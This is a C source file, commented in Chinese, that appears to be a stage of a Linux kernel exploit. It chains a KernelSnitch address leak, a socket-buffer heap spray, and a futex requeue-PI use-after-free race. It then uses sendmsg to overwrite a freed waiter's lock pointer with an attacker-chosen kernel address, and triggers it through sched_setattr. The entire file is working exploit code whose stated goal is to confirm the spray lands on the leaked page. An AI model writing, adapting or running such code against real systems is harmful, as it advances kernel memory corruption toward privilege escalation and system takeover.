/* spray_verify.c — 验证 skb 喷溅能否把 payload 落到 KernelSnitch 给出的页
 * 流程：KernelSnitch→base → skb 喷溅 → UAF → sendmsg 把 W->lock 设为 base+LOCK_OFF
 *      → sched_setattr 触发 → 调试内核的 GLLOCKDUMP 会打印该地址内容
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <linux/futex.h>
#include "kernelsnitch/kernelsnitch.h"
#include <time.h>

#define LOCK_OFF   0x1350
#define SKB_SEND   (32*1024*2)

static volatile uint32_t *f_target,*f_wait,*f_chain;
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk, waiter_tid, forged;
static int sv[2];
static uint64_t target_lock;
static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t r,d,p; };

static void *waiter_thread(void *x){
  (void)x;
  waiter_tid=gettid();
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=3;
  waiter_waiting=1;
  fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: futex returned\n"); fflush(stdout);
  while(!done_edeadlk){ for(volatile int i=0;i<20000;i++); }
  { /* forge W->lock = target_lock */
    struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
    unsigned char *raw=(unsigned char*)&sa;
    *(uint64_t*)(raw+0x08)=0ULL;
    *(uint64_t*)(raw+0x10)=target_lock;
    struct iovec iov; char b[8]="x"; iov.iov_base=b; iov.iov_len=1;
    struct msghdr m; memset(&m,0,sizeof m);
    m.msg_name=&sa; m.msg_namelen=sizeof sa; m.msg_iov=&iov; m.msg_iovlen=1;
    sendmsg(sv[0],&m,MSG_DONTWAIT);
  }
  forged=1;
  while(1){ for(volatile int i=0;i<20000;i++); }
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  return NULL;
}
int main(void){
  socketpair(AF_UNIX,SOCK_DGRAM,0,sv);
  /* 1) KernelSnitch */
  size_t mm = kernelsnitch_param(0x360, 3, (size_t)(sysconf(_SC_NPROCESSORS_ONLN)*2), 4, 1, 0);
  printf("KernelSnitch mm_struct = 0x%zx\n", mm); fflush(stdout);
  if (mm == (size_t)-1) return 1;
  uint64_t base = ((uint64_t)mm) & ~0x7fffULL;
  target_lock = base + LOCK_OFF;
  printf("base=0x%llx target_lock=0x%llx\n",(unsigned long long)base,(unsigned long long)target_lock); fflush(stdout);
  /* 2) skb 喷溅：大量 socketpair + sendmsg，payload 内含可识别模式 */
  static char buf[SKB_SEND];
  memset(buf, 0, sizeof buf);
  /* 在 payload 的 LOCK_OFF 处放识别标记 */
  for (int off = 0; off + LOCK_OFF + 0x40 < SKB_SEND; off += 32768) {
    uint64_t *p = (uint64_t*)(buf + off + LOCK_OFF);
    p[0]=0x1111111111111111ULL; p[1]=0x2222222222222222ULL;
    p[2]=0x3333333333333333ULL; p[3]=0x4444444444444444ULL;
  }
  int sprayed=0;
  for (int i=0;i<256;i++){
    int s[2]; if(socketpair(AF_UNIX,SOCK_DGRAM,0,s)) break;
    if (send(s[0], buf, sizeof buf, MSG_DONTWAIT) > 0) sprayed++;
  }
  printf("sprayed=%d\n",sprayed); fflush(stdout);
  /* 3) UAF */
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done_edeadlk=1;
  { int w=0; while(!forged && w<6000){ usleep(1000); w++; } }
  printf("forged=%d\n",forged); fflush(stdout);
  usleep(300000);
  struct sched_attr_k at;
  memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
  at.sched_nice=-5;
  long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
  printf("sched_setattr ret=%ld errno=%d\n",sr,errno); fflush(stdout);
  sleep(1);
  return 0;
}
